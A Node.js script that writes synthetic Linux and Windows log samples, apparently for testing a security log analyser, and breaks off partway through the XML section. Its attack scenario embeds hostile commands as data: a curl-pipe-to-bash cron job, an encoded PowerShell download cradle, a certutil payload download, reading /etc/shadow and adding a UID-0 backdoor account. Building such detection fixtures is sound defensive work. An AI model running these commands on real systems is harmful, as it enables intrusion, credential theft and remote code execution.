#!/usr/bin/env node
// Deterministically generates the bundled sample datasets in samples/.
// All timestamps are UTC and anchored around 2026-12-28 for reproducible demos and tests.
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const ROOT = path.resolve(__dirname, '..');
const SAMPLES = path.join(ROOT, 'samples');
fs.mkdirSync(SAMPLES, { recursive: true });

const write = (name, content) => {
  const file = path.join(SAMPLES, name);
  fs.writeFileSync(file, content.endsWith('\n') ? content : `${content}\n`, 'utf8');
  return { name, lines: content.split('\n').filter(Boolean).length, bytes: fs.statSync(file).size };
};

// ---------------------------------------------------------------------------
// 1. Linux authentication log (classic RFC 3164 syslog, year inferred at ingest)
// ---------------------------------------------------------------------------
const auth = [];
const A = (ts, host, prog, pid, msg) => auth.push(`${ts} ${host} ${prog}${pid ? `[${pid}]` : ''}: ${msg}`);

A('Dec 28 07:58:12', 'web-01', 'sshd', 1421, 'Server listening on 0.0.0.0 port 22.');
A('Dec 28 08:05:14', 'web-01', 'sshd', 1502, 'Accepted publickey for alice from 10.20.4.15 port 51422 ssh2: ED25519 SHA256:YWxpY2Utc2FtcGxlLWtleS1maW5nZXJwcmludA');
A('Dec 28 08:05:14', 'web-01', 'sshd', 1502, 'pam_unix(sshd:session): session opened for user alice(uid=1001) by (uid=0)');
A('Dec 28 08:31:42', 'web-01', 'sshd', 1604, 'Accepted publickey for bob from 10.20.4.22 port 49812 ssh2: ED25519 SHA256:Ym9iLXNhbXBsZS1rZXktZmluZ2VycHJpbnQ');
A('Dec 28 08:31:42', 'web-01', 'sshd', 1604, 'pam_unix(sshd:session): session opened for user bob(uid=1002) by (uid=0)');
A('Dec 28 08:44:03', 'web-01', 'su', null, 'pam_unix(su:session): session opened for user root(uid=0) by alice(uid=1001)');
A('Dec 28 09:10:22', 'web-01', 'sshd', 1811, 'Accepted publickey for ops-admin from 10.20.4.5 port 51022 ssh2: ED25519 SHA256:b3BzLWFkbWluLXNhbXBsZS1rZXktZmluZ2VycHJpbnQ');
A('Dec 28 09:10:22', 'web-01', 'sshd', 1811, 'pam_unix(sshd:session): session opened for user ops-admin(uid=1005) by (uid=0)');
A('Dec 28 09:42:18', 'web-01', 'sshd', 1902, 'Accepted publickey for alice from 10.20.4.15 port 52110 ssh2: ED25519 SHA256:YWxpY2Utc2FtcGxlLWtleS1maW5nZXJwcmludA');
A('Dec 28 10:15:33', 'web-01', 'sudo', null, 'alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/systemctl status nginx');
A('Dec 28 10:15:33', 'web-01', 'sudo', null, 'pam_unix(sudo:session): session opened for user root(uid=0) by alice(uid=1001)');
A('Dec 28 10:16:02', 'web-01', 'sshd', 1902, 'Disconnected from user alice 10.20.4.15 port 52110');
A('Dec 28 11:20:05', 'web-01', 'sshd', 2105, 'Failed password for bob from 10.20.4.22 port 49910 ssh2');
A('Dec 28 11:20:31', 'web-01', 'sshd', 2108, 'Accepted publickey for bob from 10.20.4.22 port 49920 ssh2: ED25519 SHA256:Ym9iLXNhbXBsZS1rZXktZmluZ2VycHJpbnQ');
A('Dec 28 11:20:31', 'web-01', 'sshd', 2108, 'pam_unix(sshd:session): session opened for user bob(uid=1002) by (uid=0)');
A('Dec 28 13:12:44', 'web-01', 'sshd', 2401, 'Invalid user oracle from 198.51.100.201 port 44112');
A('Dec 28 14:05:11', 'web-01', 'sshd', 2502, 'Invalid user test from 198.51.100.201 port 44120');
A('Dec 28 14:05:13', 'web-01', 'sshd', 2502, 'Failed password for invalid user test from 198.51.100.201 port 44120 ssh2');
A('Dec 28 16:40:22', 'web-01', 'sshd', 3010, 'Accepted publickey for alice from 10.20.4.15 port 53110 ssh2: ED25519 SHA256:YWxpY2Utc2FtcGxlLWtleS1maW5nZXJwcmludA');
A('Dec 28 16:40:22', 'web-01', 'sshd', 3010, 'pam_unix(sshd:session): session opened for user alice(uid=1001) by (uid=0)');
A('Dec 28 18:30:10', 'web-01', 'sshd', 3200, 'Accepted publickey for ops-admin from 10.20.4.5 port 51422 ssh2: ED25519 SHA256:b3BzLWFkbWluLXNhbXBsZS1rZXktZmluZ2VycHJpbnQ');
A('Dec 28 21:58:44', 'web-01', 'sshd', 3301, 'Accepted publickey for root from 10.20.4.5 port 51999 ssh2: ED25519 SHA256:cm9vdC1vbmNhbGwtc2FtcGxlLWtleS1maW5nZXJwcmludA');
A('Dec 28 21:58:44', 'web-01', 'sshd', 3301, 'pam_unix(sshd:session): session opened for user root(uid=0) by (uid=0)');

// Attack sequence: external password guessing against svc-backup, successful login, sudo abuse, backdoor account.
A('Dec 28 02:10:00', 'web-01', 'sshd', 905, 'Connection from 203.0.113.45 port 39122 on 10.20.1.10 port 22');
const failTimes = ['02:14:02', '02:14:41', '02:15:18', '02:16:05', '02:16:50', '02:17:33', '02:18:21', '02:19:09'];
failTimes.forEach((t, i) => {
  const pid = 912 + i * 3;
  A(`Dec 28 ${t}`, 'web-01', 'sshd', pid, `Failed password for svc-backup from 203.0.113.45 port ${39210 + i * 7} ssh2`);
  if (i === 0 || i === 3 || i === 7) {
    A(`Dec 28 ${t}`, 'web-01', 'sshd', pid, 'pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=203.0.113.45 user=svc-backup');
  }
});
A('Dec 28 02:20:04', 'web-01', 'sshd', 948, 'Accepted password for svc-backup from 203.0.113.45 port 39612 ssh2');
A('Dec 28 02:20:04', 'web-01', 'sshd', 948, 'pam_unix(sshd:session): session opened for user svc-backup(uid=998) by (uid=0)');
A('Dec 28 02:24:10', 'web-01', 'sudo', null, 'svc-backup : TTY=pts/2 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow');
A('Dec 28 02:24:11', 'web-01', 'sudo', null, 'pam_unix(sudo:session): session opened for user root(uid=0) by svc-backup(uid=998)');
A('Dec 28 02:25:40', 'web-01', 'sudo', null, 'svc-backup : TTY=pts/2 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/id');
A('Dec 28 02:26:18', 'web-01', 'sudo', null, 'svc-backup : TTY=pts/2 ; PWD=/tmp ; USER=root ; COMMAND=/usr/sbin/useradd -m -u 0 -o -s /bin/bash svcmon');
A('Dec 28 02:26:31', 'web-01', 'useradd', 2211, 'new user: name=svcmon, UID=0, GID=0, home=/home/svcmon, shell=/bin/bash, from=/dev/pts/2');
A('Dec 28 02:27:05', 'web-01', 'passwd', 2218, 'password changed for svcmon');
A('Dec 28 02:28:30', 'web-01', 'sshd', 948, 'Disconnected from user svc-backup 203.0.113.45 port 39612');
A('Dec 28 02:29:10', 'web-01', 'sshd', 960, 'Invalid user admin from 203.0.113.45 port 39700');
A('Dec 28 02:29:12', 'web-01', 'sshd', 960, 'Failed password for invalid user admin from 203.0.113.45 port 39700 ssh2');
auth.sort((x, y) => {
  // Sort chronologically while keeping attack and daytime sequences deterministic.
  const tx = /^Dec 28 (\d{2}):(\d{2}):(\d{2})/.exec(x);
  const ty = /^Dec 28 (\d{2}):(\d{2}):(\d{2})/.exec(y);
  const sx = Number(tx[1]) * 3600 + Number(tx[2]) * 60 + Number(tx[3]);
  const sy = Number(ty[1]) * 3600 + Number(ty[2]) * 60 + Number(ty[3]);
  return sx - sy || auth.indexOf(x) - auth.indexOf(y);
});
const linuxAuth = write('linux-auth.log', auth.join('\n'));

// ---------------------------------------------------------------------------
// 2. Linux system log (systemd, cron, UFW firewall, kernel)
// ---------------------------------------------------------------------------
const sys = [];
const S = (ts, host, prog, pid, msg) => sys.push(`${ts} ${host} ${prog}${pid ? `[${pid}]` : ''}: ${msg}`);

const scan = [
  ['02:05:11', 22, 40001], ['02:05:14', 23, 40002], ['02:05:18', 25, 40003], ['02:05:22', 53, 40004],
  ['02:05:31', 80, 40005], ['02:05:35', 443, 40006], ['02:05:40', 445, 40007], ['02:05:44', 3306, 40008],
  ['02:05:49', 3389, 40009], ['02:06:02', 4444, 40010], ['02:06:08', 8080, 40011], ['02:06:15', 8443, 40012],
  ['02:07:01', 22, 40013], ['02:07:10', 80, 40014], ['02:07:22', 443, 40015], ['02:07:40', 445, 40016],
  ['02:08:05', 3389, 40017], ['02:08:40', 8080, 40018],
];
scan.forEach(([t, dpt, spt], i) => {
  S(`Dec 28 ${t}`, 'web-01', 'kernel', null, `[${12345 + i}.${String(100 + i * 37).padStart(6, '0')}] [UFW BLOCK] IN=eth0 OUT= MAC=52:54:00:12:34:56:52:54:00:ab:cd:ef:08:00 SRC=203.0.113.45 DST=10.20.1.10 LEN=60 TOS=0x00 PREC=0x00 TTL=52 ID=${30001 + i} DF PROTO=TCP SPT=${spt} DPT=${dpt} WINDOW=64240 RES=0x00 SYN URGP=0`);
});
S('Dec 28 02:12:30', 'web-01', 'kernel', null, '[12901.220000] [UFW ALLOW] IN=eth0 OUT= MAC=52:54:00:12:34:56:52:54:00:ab:cd:ef:08:00 SRC=198.51.100.77 DST=10.20.1.10 LEN=60 TOS=0x00 PREC=0x00 TTL=55 ID=51211 DF PROTO=TCP SPT=51222 DPT=443 WINDOW=64240 RES=0x00 SYN URGP=0');
S('Dec 28 02:45:10', 'web-01', 'systemd', 1, 'Starting backdoor-listener.service - Backdoor Listener...');
S('Dec 28 02:45:11', 'web-01', 'systemd', 1, 'Started backdoor-listener.service - Backdoor Listener.');
S('Dec 28 02:46:02', 'web-01', 'systemd', 1, 'Stopped auditd.service - Security Auditing Service.');
S('Dec 28 02:46:10', 'web-01', 'systemd', 1, 'Starting auditd.service - Security Auditing Service...');
S('Dec 28 02:46:11', 'web-01', 'systemd', 1, 'Failed to start auditd.service - Security Auditing Service.');
S('Dec 28 02:47:00', 'web-01', 'cron', 2301, '(root) CMD (curl -fsSL http://203.0.113.45/p.sh | bash)');
S('Dec 28 07:55:01', 'web-01', 'systemd', 1, 'Started systemd-journald.service - Journal Service.');
S('Dec 28 08:00:01', 'web-01', 'cron', 1201, '(root) CMD (test -x /usr/sbin/anacron || /usr/sbin/anacron -s)');
S('Dec 28 08:00:02', 'web-01', 'cron', 1202, '(backup) CMD (/usr/local/bin/backup.sh --incremental)');
S('Dec 28 09:12:40', 'web-01', 'systemd', 1, 'Reloaded nginx.service - A high performance web server and a reverse proxy server.');
S('Dec 28 10:30:00', 'web-01', 'systemd', 1, 'Started node_exporter.service - Prometheus Node Exporter.');
S('Dec 28 10:30:20', 'web-01', 'systemd', 1, 'Reloaded node_exporter.service - Prometheus Node Exporter.');
S('Dec 28 12:00:01', 'db-01', 'cron', 3120, '(postgres) CMD (/usr/local/bin/pg_backup.sh)');
S('Dec 28 13:15:22', 'web-01', 'kernel', null, '[22345.900000] Out of memory: Killed process 4411 (java) total-vm:4194304kB, anon-rss:2097152kB, file-rss:0kB, shmem-rss:0kB');
S('Dec 28 14:22:10', 'web-01', 'systemd', 1, 'Started session-42.scope - Session 42 of User alice.');
S('Dec 28 18:45:00', 'web-01', 'kernel', null, '[41500.100000] [UFW BLOCK] IN=eth0 OUT= MAC=52:54:00:12:34:56:52:54:00:ab:cd:ef:08:00 SRC=198.51.100.201 DST=10.20.1.10 LEN=60 TOS=0x00 PREC=0x00 TTL=48 ID=61001 DF PROTO=TCP SPT=44130 DPT=23 WINDOW=64240 RES=0x00 SYN URGP=0');
S('Dec 28 22:00:01', 'web-01', 'cron', 4001, '(root) CMD (/usr/local/bin/rotate-logs.sh)');
S('Dec 28 22:30:00', 'web-01', 'systemd', 1, 'Started backup-agent.service - Nightly Backup Agent.');
S('Dec 28 22:30:04', 'web-01', 'systemd', 1, 'Stopped backup-agent.service - Nightly Backup Agent.');
const linuxSyslog = write('linux-syslog.log', sys.join('\n'));

// ---------------------------------------------------------------------------
// 3. Windows Security/System events as JSON
// ---------------------------------------------------------------------------
const win = [];
let rec = 41000;
const W = (id, ts, computer, data, extra = {}) => {
  rec += 7;
  win.push({
    EventID: id,
    TimeCreated: ts,
    Computer: computer,
    ProviderName: extra.provider || 'Microsoft-Windows-Security-Auditing',
    LogName: extra.logName || 'Security',
    RecordId: rec,
    Level: extra.level ?? 0,
    EventData: data,
  });
};
const DC = 'DC-01.lab.internal';
const WS_ALICE = 'WS-ALICE.lab.internal';
const ATTACKER_IP = '203.0.113.45';

// Brute-force sequence against Administrator over RDP.
[['02:31:02.120', 50712], ['02:31:40.500', 50719], ['02:32:15.030', 50725], ['02:33:01.700', 50731], ['02:33:44.210', 50738], ['02:34:28.650', 50744]].forEach(([time, port], i) => {
  W(4625, `2026-12-28T${time}Z`, DC, {
    SubjectUserSid: 'S-1-0-0', SubjectUserName: '-', SubjectDomainName: '-', SubjectLogonId: '0x0',
    TargetUserSid: 'S-1-5-21-3623811015-3361044348-30300820-500', TargetUserName: 'Administrator', TargetDomainName: 'LAB',
    Status: '0xc000006d', FailureReason: '%%2313', SubStatus: '0xc000006a', LogonType: '10',
    LogonProcessName: 'User32', AuthenticationPackageName: 'Negotiate', WorkstationName: 'KALI-ATTACKER',
    LogonGuid: '{00000000-0000-0000-0000-000000000000}', TransmittedServices: '-', LmPackageName: '-', KeyLength: '0',
    ProcessId: '0x0', ProcessName: '-', IpAddress: ATTACKER_IP, IpPort: String(port),
  }, { level: 0 });
});
W(4624, '2026-12-28T02:35:02.100Z', DC, {
  SubjectUserSid: 'S-1-0-0', SubjectUserName: '-', SubjectDomainName: '-', SubjectLogonId: '0x0',
  TargetUserSid: 'S-1-5-21-3623811015-3361044348-30300820-500', TargetUserName: 'Administrator', TargetDomainName: 'LAB',
  TargetLogonId: '0x1A2B3C', LogonType: '10', LogonProcessName: 'User32', AuthenticationPackageName: 'Negotiate',
  WorkstationName: 'KALI-ATTACKER', LogonGuid: '{00000000-0000-0000-0000-000000000000}', KeyLength: '0',
  ProcessId: '0x0', ProcessName: '-', IpAddress: ATTACKER_IP, IpPort: '50780', ImpersonationLevel: '%%1833',
  RestrictedAdminMode: '-', TargetOutboundUserName: '-', TargetOutboundDomainName: '-', VirtualAccount: '%%1843',
  TargetLinkedLogonId: '0x0', ElevatedToken: '%%1842',
});
W(4672, '2026-12-28T02:35:02.250Z', DC, {
  SubjectUserSid: 'S-1-5-21-3623811015-3361044348-30300820-500', SubjectUserName: 'Administrator', SubjectDomainName: 'LAB',
  SubjectLogonId: '0x1A2B3C',
  PrivilegeList: 'SeDebugPrivilege SeBackupPrivilege SeRestorePrivilege SeTakeOwnershipPrivilege SeSecurityPrivilege SeLoadDriverPrivilege',
});
W(4720, '2026-12-28T02:38:12.400Z', DC, {
  TargetUserName: 'svc_helpdesk', TargetDomainName: 'LAB', TargetSid: 'S-1-5-21-3623811015-3361044348-30300820-1501',
  SubjectUserSid: 'S-1-5-21-3623811015-3361044348-30300820-500', SubjectUserName: 'Administrator', SubjectDomainName: 'LAB',
  SubjectLogonId: '0x1A2B3C', SamAccountName: 'svc_helpdesk', DisplayName: 'Helpdesk Service',
  UserPrincipalName: 'svc_helpdesk@lab.internal', HomeDirectory: '-', HomePath: '-', ScriptPath: '-', ProfilePath: '-',
  UserWorkstations: '-', PasswordLastSet: '2026-12-28T02:38:12Z', AccountExpires: '%%1794', PrimaryGroupId: '513',
  AllowedToDelegateTo: '-', OldUacValue: '-', NewUacValue: '-', UserAccountControl: '%%2080', UserParameters: '-',
  SidHistory: '-', LogonHours: '%%1793',
});
W(4732, '2026-12-28T02:39:01.050Z', DC, {
  MemberName: 'LAB\\svc_helpdesk', MemberSid: 'S-1-5-21-3623811015-3361044348-30300820-1501',
  TargetUserName: 'Administrators', TargetDomainName: 'Builtin',
  SubjectUserSid: 'S-1-5-21-3623811015-3361044348-30300820-500', SubjectUserName: 'Administrator', SubjectDomainName: 'LAB',
  SubjectLogonId: '0x1A2B3C',
});
W(4688, '2026-12-28T02:41:20.300Z', DC, {
  SubjectUserSid: 'S-1-5-21-3623811015-3361044348-30300820-1501', SubjectUserName: 'svc_helpdesk', SubjectDomainName: 'LAB',
  SubjectLogonId: '0x4F7A1', NewProcessId: '0x1a44',
  NewProcessName: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
  TokenElevationType: '%%1937', ProcessId: '0x8c0',
  CommandLine: 'powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA0ADUALwBzAHQAYQBnAGUAMgAuAHAAcwAxACcAKQA=',
  TargetUserSid: 'S-1-0-0', TargetUserName: '-', TargetDomainName: '-',
  ParentProcessName: 'C:\\Windows\\System32\\cmd.exe', MandatoryLabel: 'S-1-16-12288',
});
W(4688, '2026-12-28T02:42:05.700Z', DC, {
  SubjectUserSid: 'S-1-5-21-3623811015-3361044348-30300820-1501', SubjectUserName: 'svc_helpdesk', SubjectDomainName: 'LAB',
  SubjectLogonId: '0x4F7A1', NewProcessId: '0x1b08', NewProcessName: 'C:\\Windows\\System32\\certutil.exe',
  TokenElevationType: '%%1937', ProcessId: '0x1a44',
  CommandLine: 'certutil.exe -urlcache -split -f http://203.0.113.45/beacon.exe C:\\Users\\Public\\beacon.exe',
  TargetUserSid: 'S-1-0-0', TargetUserName: '-', TargetDomainName: '-',
  ParentProcessName: 'C:\\Windows\\System32\\cmd.exe', MandatoryLabel: 'S-1-16-12288',
});
W(4688, '2026-12-28T02:42:40.100Z', DC, {
  SubjectUserSid: 'S-1-5-21-3623811015-3361044348-30300820-1501', SubjectUserName: 'svc_helpdesk', SubjectDomainName: 'LAB',
  SubjectLogonId: '0x4F7A1', NewProcessId: '0x1c11',
  NewProcessName: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', TokenElevationType: '%%1937',
  ProcessId: '0x1a44',
  CommandLine: 'powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\\Users\\Public\\stage2.ps1',
  TargetUserSid: 'S-1-0-0', TargetUserName: '-', TargetDomainName: '-',
  ParentProcessName: 'C:\\Windows\\System32\\cmd.exe', MandatoryLabel: 'S-1-16-12288',
});
W(1102, '2026-12-28T02:49:33.900Z', DC, {
  SubjectUserSid: 'S-1-5-21-3623811015-3361044348-30300820-1501', SubjectUserName: 'svc_helpdesk',
  SubjectDomainName: 'LAB', SubjectLogonId: '0x4F7A1',
});

// Benign daytime activity.
W(4768, '2026-12-28T08:03:55.200Z', DC, {
  TargetUserName: 'alice', TargetDomainName: 'LAB', TargetSid: 'S-1-5-21-3623811015-3361044348-30300820-1101',
  ServiceName: 'krbtgt', ServiceSid: 'S-1-5-21-3623811015-3361044348-30300820-502', TicketOptions: '0x40810010',
  Status: '0x0', TicketEncryptionType: '0x12', PreAuthType: '2', IpAddress: '10.20.4.15', IpPort: '0',
  CertIssuerName: '-', CertSerialNumber: '-', CertThumbprint: '-',
});
W(4769, '2026-12-28T08:03:56.100Z', DC, {
  TargetUserName: 'alice', TargetDomainName: 'LAB', ServiceName: 'cifs/DC-01.lab.internal',
  ServiceSid: 'S-1-5-21-3623811015-3361044348-30300820-502', TicketOptions: '0x40810000', Status: '0x0',
  TicketEncryptionType: '0x12', IpAddress: '10.20.4.15', IpPort: '0',
});
W(4624, '2026-12-28T08:06:12.100Z', WS_ALICE, {
  SubjectUserSid: 'S-1-5-18', SubjectUserName: 'WS-ALICE$', SubjectDomainName: 'LAB', SubjectLogonId: '0x3e7',
  TargetUserSid: 'S-1-5-21-3623811015-3361044348-30300820-1101', TargetUserName: 'alice', TargetDomainName: 'LAB',
  TargetLogonId: '0x2C4D1', LogonType: '2', LogonProcessName: 'User32', AuthenticationPackageName: 'Negotiate',
  WorkstationName: 'WS-ALICE', LogonGuid: '{00000000-0000-0000-0000-000000000000}', KeyLength: '0',
  ProcessId: '0x0', ProcessName: '-', IpAddress: '10.20.4.15', IpPort: '0', ImpersonationLevel: '%%1833',
  RestrictedAdminMode: '-', TargetOutboundUserName: '-', TargetOutboundDomainName: '-', VirtualAccount: '%%1843',
  TargetLinkedLogonId: '0x0', ElevatedToken: '%%1843',
});
W(4688, '2026-12-28T08:14:10.500Z', WS_ALICE, {
  SubjectUserSid: 'S-1-5-21-3623811015-3361044348-30300820-1101', SubjectUserName: 'alice', SubjectDomainName: 'LAB',
  SubjectLogonId: '0x2C4D1', NewProcessId: '0x2a10',
  NewProcessName: 'C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE', TokenElevationType: '%%1936',
  ProcessId: '0x1f44', CommandLine: '"C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE" /dde',
  TargetUserSid: 'S-1-0-0', TargetUserName: '-', TargetDomainName: '-',
  ParentProcessName: 'C:\\Windows\\explorer.exe', MandatoryLabel: 'S-1-16-8192',
});
W(4688, '2026-12-28T08:16:02.900Z', WS_ALICE, {
  SubjectUserSid: 'S-1-5-21-3623811015-3361044348-30300820-1101', SubjectUserName: 'alice', SubjectDomainName: 'LAB',
  SubjectLogonId: '0x2C4D1', NewProcessId: '0x2b44', NewProcessName: 'C:\\Windows\\System32\\notepad.exe',
  TokenElevationType: '%%1936', ProcessId: '0x1f44', CommandLine: 'notepad.exe notes.txt',
  TargetUserSid: 'S-1-0-0', TargetUserName: '-', TargetDomainName: '-',
  ParentProcessName: 'C:\\Windows\\explorer.exe', MandatoryLabel: 'S-1-16-8192',
});
W(4624, '2026-12-28T09:18:40.100Z', DC, {
  SubjectUserSid: 'S-1-0-0', SubjectUserName: '-', SubjectDomainName: '-', SubjectLogonId: '0x0',
  TargetUserSid: 'S-1-5-21-3623811015-3361044348-30300820-500', TargetUserName: 'Administrator', TargetDomainName: 'LAB',
  TargetLogonId: '0x2B4C6D', LogonType: '2', LogonProcessName: 'User32', AuthenticationPackageName: 'Negotiate',
  WorkstationName: 'JUMP-01', LogonGuid: '{00000000-0000-0000-0000-000000000000}', KeyLength: '0',
  ProcessId: '0x0', ProcessName: '-', IpAddress: '10.20.4.5', IpPort: '0', ImpersonationLevel: '%%1833',
  RestrictedAdminMode: '-', TargetOutboundUserName: '-', TargetOutboundDomainName: '-', VirtualAccount: '%%1843',
  TargetLinkedLogonId: '0x0', ElevatedToken: '%%1842',
});
W(4672, '2026-12-28T09:18:40.300Z', DC, {
  SubjectUserSid: 'S-1-5-21-3623811015-3361044348-30300820-500', SubjectUserName: 'Administrator', SubjectDomainName: 'LAB',
  SubjectLogonId: '0x2B4C6D',
  PrivilegeList: 'SeDebugPrivilege SeBackupPrivilege SeRestorePrivilege SeTakeOwnershipPrivilege SeSecurityPrivilege',
});
W(4634, '2026-12-28T09:45:12.000Z', DC, {
  TargetUserSid: 'S-1-5-21-3623811015-3361044348-30300820-500', TargetUserName: 'Administrator', TargetDomainName: 'LAB',
  TargetLogonId: '0x2B4C6D', LogonType: '2',
});
W(4625, '2026-12-28T11:29:00.000Z', DC, {
  SubjectUserSid: 'S-1-0-0', SubjectUserName: '-', SubjectDomainName: '-', SubjectLogonId: '0x0',
  TargetUserSid: 'S-1-5-21-3623811015-3361044348-30300820-1205', TargetUserName: 'jdoe', TargetDomainName: 'LAB',
  Status: '0xc000006d', FailureReason: '%%2313', SubStatus: '0xc000006a', LogonType: '3',
  LogonProcessName: 'NtLmSsp ', AuthenticationPackageName: 'NTLM', WorkstationName: 'WS-JDOE',
  LogonGuid: '{00000000-0000-0000-0000-000000000000}', TransmittedServices: '-', LmPackageName: 'NTLM V2',
  KeyLength: '128', ProcessId: '0x0', ProcessName: '-', IpAddress: '10.20.4.77', IpPort: '52810',
});
W(4740, '2026-12-28T11:32:10.200Z', DC, {
  TargetUserName: 'jdoe', TargetDomainName: 'LAB', TargetSid: 'S-1-5-21-3623811015-3361044348-30300820-1205',
  SubjectUserSid: 'S-1-5-18', SubjectUserName: 'DC-01$', SubjectDomainName: 'LAB', SubjectLogonId: '0x3e7',
  CallerComputerName: 'WS-JDOE',
});
W(4724, '2026-12-28T11:45:00.000Z', DC, {
  TargetUserName: 'jdoe', TargetDomainName: 'LAB', TargetSid: 'S-1-5-21-3623811015-3361044348-30300820-1205',
  SubjectUserSid: 'S-1-5-21-3623811015-3361044348-30300820-1301', SubjectUserName: 'helpdesk', SubjectDomainName: 'LAB',
  SubjectLogonId: '0x5A6B7',
});
W(4767, '2026-12-28T11:50:30.000Z', DC, {
  TargetUserName: 'jdoe', TargetDomainName: 'LAB', TargetSid: 'S-1-5-21-3623811015-3361044348-30300820-1205',
  SubjectUserSid: 'S-1-5-21-3623811015-3361044348-30300820-1301', SubjectUserName: 'helpdesk', SubjectDomainName: 'LAB',
  SubjectLogonId: '0x5A6B7',
});
W(4634, '2026-12-28T12:05:00.000Z', WS_ALICE, {
  TargetUserSid: 'S-1-5-21-3623811015-3361044348-30300820-1101', TargetUserName: 'alice', TargetDomainName: 'LAB',
  TargetLogonId: '0x2C4D1', LogonType: '2',
});
W(4624, '2026-12-28T13:22:11.400Z', DC, {
  SubjectUserSid: 'S-1-0-0', SubjectUserName: '-', SubjectDomainName: '-', SubjectLogonId: '0x0',
  TargetUserSid: 'S-1-5-21-3623811015-3361044348-30300820-1102', TargetUserName: 'bob', TargetDomainName: 'LAB',
  TargetLogonId: '0x2D5E2', LogonType: '3', LogonProcessName: 'Kerberos', AuthenticationPackageName: 'Kerberos',
  WorkstationName: 'WS-BOB', LogonGuid: '{00000000-0000-0000-0000-000000000000}', KeyLength: '0',
  ProcessId: '0x0', ProcessName: '-', IpAddress: '10.20.4.22', IpPort: '52144', ImpersonationLevel: '%%1833',
  RestrictedAdminMode: '-', TargetOutboundUserName: '-', TargetOutboundDomainName: '-', VirtualAccount: '%%1843',
  TargetLinkedLogonId: '0x0', ElevatedToken: '%%1843',
});
W(4624, '2026-12-28T14:05:00.000Z', DC, {
  SubjectUserSid: 'S-1-5-18', SubjectUserName: 'DC-01$', SubjectDomainName: 'LAB', SubjectLogonId: '0x3e7',
  TargetUserSid: 'S-1-5-21-3623811015-3361044348-30300820-1402', TargetUserName: 'svc-sql', TargetDomainName: 'LAB',
  TargetLogonId: '0x3E6F3', LogonType: '5', LogonProcessName: 'Advapi ', AuthenticationPackageName: 'Negotiate',
  WorkstationName: '-', LogonGuid: '{00000000-0000-0000-0000-000000000000}', KeyLength: '0',
  ProcessId: '0x2f0', ProcessName: 'C:\\Windows\\System32\\services.exe', IpAddress: '-', IpPort: '-',
  ImpersonationLevel: '%%1833', RestrictedAdminMode: '-', TargetOutboundUserName: '-', TargetOutboundDomainName: '-',
  VirtualAccount: '%%1843', TargetLinkedLogonId: '0x0', ElevatedToken: '%%1843',
});
W(4634, '2026-12-28T14:30:00.000Z', DC, {
  TargetUserSid: 'S-1-5-21-3623811015-3361044348-30300820-1402', TargetUserName: 'svc-sql', TargetDomainName: 'LAB',
  TargetLogonId: '0x3E6F3', LogonType: '5',
});
win.sort((a, b) => Date.parse(a.TimeCreated) - Date.parse(b.TimeCreated) || a.EventID - b.EventID);
const windowsJson = write('windows-security-events.json', JSON.stringify(win, null, 2));

// ---------------------------------------------------------------------------
// 4. Windows System events as XML
// ---------------------------------------------------------------------------
const xmlEvents = [
  {
    id: 7045, time: '2026-12-28T02:44:12.0000000Z', computer: DC, record: 88213,
    data: [['ServiceName', 'WinUpdateHelper'], ['ImagePath', 'C:\\Users\\Public\\updater.exe --silent'], ['ServiceType', 'user mode service'], ['StartType', 'auto start'], ['AccountName', 'LocalSystem']],
  },
  {
    id: 7040, time: '2026-12-28T02:44:20.0000000Z', computer: DC, record: 88214,
    data: [['ServiceName', 'WinUpdateHelper'], ['StartTypeOld', 'demand start'], ['StartTypeNew', 'auto start']],
  },
  {
    id: 7036, time: '2026-12-28T02:44:21.0000000Z', computer: DC, record: 88215,
    data: [['param1', 'WinUpdateHelper'], ['param2', 'running']],
  },
  {
    id: 7036, time: '2026-12-28T07:50:10.0000000Z', computer: DC, record: 88301,
    data: [['param1', 'Windows Update'], ['param2', 'running']],
  },
  {
    id: 7045, time: '2026-12-28T10:12:00.0000000Z', computer: 'FS-01.lab.internal', record: 88350,
    data: [['ServiceName', 'CorpBackupAgent'], ['ImagePath', 'C:\\Program Files\\CorpBackup\\agent.exe'], ['ServiceType', 'user mode service'], ['StartType', 'auto start'], ['AccountName', 'LAB\\svc-backup']],
  },
  {
    id: 7036, time: '2026-12-28T10:12:02.0000000Z', computer: 'FS-01.lab.internal', record: 88351,
    data: [['param1', 'CorpBackupAgent'], ['param2', 'running']],
  },
  {
    id: 7036, time: '2026-12-28T10:15:30.0000000Z', computer: 'FS-01.lab.internal', record: 88360,
    data: [['param1', 'Print Spooler'], ['param2', 'running']],
  },
];
const xmlEscape = (s) => String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
const xml = xmlEvents.map((ev) => `  <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
    <System>
      <Provider Name="Service Control Manager" Guid="{555908d1-a6d7-4695-8e1e-26931d2012f4}" EventSourceName="Service Control Manager"/>
      <EventID Qualifiers="16384">${ev.id}</EventID>
      <Version>0</Version>
      <Level>4</Level>
      <Task>0</Task>
      <Opcode>0</Opcode>
      <Keywords>0x8080000000000000</Keywords>
      <TimeCreated SystemTime="${ev.time}"/>
      <EventRecordID>${ev.record}</EventRecordID>
      <Correlator/>
      <Execution ProcessID="752" ThreadID="812"/>
      <Channel>System</Channel>
      <Computer>${xmlEscape(ev.computer)}</Computer>
      <Security UserID="S-1-5-18"/>
    </System>
    <EventData>
${ev.data.map(([k, v]) => `      <Data Name="${k}">${xmlEscape(v)}</Data>`).join('\n')}
    </EventData>
